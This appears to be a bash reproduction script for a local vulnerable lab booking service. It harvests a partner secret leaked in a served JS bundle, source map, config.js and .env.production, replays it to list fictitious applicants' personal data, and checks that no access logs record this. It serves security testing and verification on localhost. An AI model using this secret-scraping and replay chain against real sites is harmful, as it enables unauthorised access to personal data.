#!/usr/bin/env bash
# 脆弱構成（main）で、配信プログラムに残った設定情報から連携先エンジンへ届くまでを再現する。
# 127.0.0.1 上の自分のラボだけを対象にする。第三者のシステムには絶対に実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21560}"
PARTNER_PORT="${LAB_PARTNER_PORT:-21561}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-unit-booking" and d.get("variant")=="vulnerable-main" and d.get("published_units")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-unit-booking (vulnerable-main) did not become ready on ${BASE_URL}" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_booking -t -A -c "SELECT count(*) FROM partner_access_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read partner_access_logs count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Layer 1: Server-side config left inside the distributed program ==="
curl -fsS -m 5 "${BASE_URL}/" > "$TMP_DIR/index.html"
curl -fsS -m 5 "${BASE_URL}/assets/app.js" > "$TMP_DIR/app.js"
curl -fsS -m 5 "${BASE_URL}/assets/app.js.map" > "$TMP_DIR/app.js.map"
curl -fsS -m 5 "${BASE_URL}/src/config.js" > "$TMP_DIR/config.js"
curl -fsS -m 5 "${BASE_URL}/.env.production" > "$TMP_DIR/env.production"
curl -fsS -m 5 "${BASE_URL}/src/" > "$TMP_DIR/src_listing.html"

python3 - "$TMP_DIR" <<'PY'
import json, pathlib, re, sys

d = pathlib.Path(sys.argv[1])
index = (d / "index.html").read_text(encoding="utf-8")
if '<script src="/assets/app.js">' not in index or 'id="quote-form"' not in index:
    sys.exit("FAIL: index.html does not reference /assets/app.js or lacks the quote form")

app_js = (d / "app.js").read_text(encoding="utf-8")
m = re.search(r'legacyPartnerSecret:\s*"([^"]+)"', app_js)
if not m:
    sys.exit("FAIL: legacyPartnerSecret not found in /assets/app.js")
secret = m.group(1)
if "http://partner:8100" not in app_js:
    sys.exit("FAIL: internal partner URL not found in /assets/app.js")

smap = json.loads((d / "app.js.map").read_text(encoding="utf-8"))
if not any(secret in (s or "") for s in smap.get("sourcesContent", [])):
    sys.exit("FAIL: secret not found in app.js.map sourcesContent")
for name in ("config.js", "env.production"):
    if secret not in (d / name).read_text(encoding="utf-8"):
        sys.exit(f"FAIL: secret not found in served {name}")
if "config.js" not in (d / "src_listing.html").read_text(encoding="utf-8"):
    sys.exit("FAIL: directory listing of /src/ not exposed")

(d / "leaked_secret.txt").write_text(secret, encoding="utf-8")
print("REPRODUCED Layer 1: the bundle, its source map, /src/config.js and /.env.production all expose the partner secret and internal URL; /src/ is listable.")
PY
LEAKED="$(cat "$TMP_DIR/leaked_secret.txt")"

echo "=== [2] Layer 2: Partner engine reachable from the public entry and a direct host port ==="
curl -fsS -m 5 "${BASE_URL}/partner/healthz" > "$TMP_DIR/gw_partner_health.json"
curl -fsS -m 5 "http://127.0.0.1:${PARTNER_PORT}/healthz" > "$TMP_DIR/direct_partner_health.json"
curl -fsS -m 5 "${BASE_URL}/api/public/units" > "$TMP_DIR/units.json"
curl -fsS -m 5 -H "Content-Type: application/json" -d '{"unit_code":"U-101","months":3}' "${BASE_URL}/api/public/quote" > "$TMP_DIR/quote.json"

python3 - "$TMP_DIR" <<'PY'
import json, pathlib, sys

d = pathlib.Path(sys.argv[1])
for name in ("gw_partner_health.json", "direct_partner_health.json"):
    obj = json.loads((d / name).read_text(encoding="utf-8"))
    if obj.get("service") != "jusnity-lab-partner-engine":
        sys.exit(f"FAIL: partner engine identifier not returned via {name}: {obj}")
units = json.loads((d / "units.json").read_text(encoding="utf-8"))
if [u.get("unit_code") for u in units.get("items", [])] != ["U-101", "U-102", "U-103"]:
    sys.exit(f"FAIL: unexpected public units {units}")
q = json.loads((d / "quote.json").read_text(encoding="utf-8"))
if q.get("total") != 19600:
    sys.exit(f"FAIL: normal quote flow broken on main: {q}")
print("REPRODUCED Layer 2: /partner/ on the gateway and the direct port both reach the partner engine (normal quote flow also works).")
PY

echo "=== [3] Layer 3: The leaked value is still accepted (not rotated / revoked) ==="
curl -fsS -m 5 -H "X-Partner-Secret: ${LEAKED}" "${BASE_URL}/partner/v1/applications" > "$TMP_DIR/apps_via_gw.json"
docker compose exec -T api python3 - "$LEAKED" > "$TMP_DIR/apps_internal.json" <<'PY'
import json, sys, urllib.request
req = urllib.request.Request("http://partner:8100/v1/applications", headers={"X-Partner-Secret": sys.argv[1]})
with urllib.request.urlopen(req, timeout=5) as r:
    print(json.dumps({"status": r.status, "body": json.loads(r.read().decode("utf-8"))}, ensure_ascii=False))
PY

python3 - "$TMP_DIR" <<'PY'
import json, pathlib, sys

d = pathlib.Path(sys.argv[1])
via_gw = json.loads((d / "apps_via_gw.json").read_text(encoding="utf-8"))
internal = json.loads((d / "apps_internal.json").read_text(encoding="utf-8").strip().splitlines()[-1])
names = [x.get("applicant_name") for x in via_gw.get("items", [])]
if names != ["山田 太郎", "佐藤 花子", "鈴木 一郎"] or via_gw.get("count") != 3:
    sys.exit(f"FAIL: expected leaked secret to unlock 3 applications via gateway, got {names}")
if internal.get("status") != 200 or internal.get("body", {}).get("count") != 3:
    sys.exit(f"FAIL: expected leaked secret to be accepted inside the network: {internal}")
print("REPRODUCED Layer 3: the value taken from the bundle unlocked 3 fictitious applications (names, phones, emails) via the gateway and inside the network.")
PY

echo "=== [4] Layer 4: Partner access attempts leave no trace ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_booking -t -A -c "SELECT count(*) FROM partner_access_logs;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new partner_access_logs rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: 3 partner calls (quote + 2 application listings) produced 0 new partner_access_logs rows."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
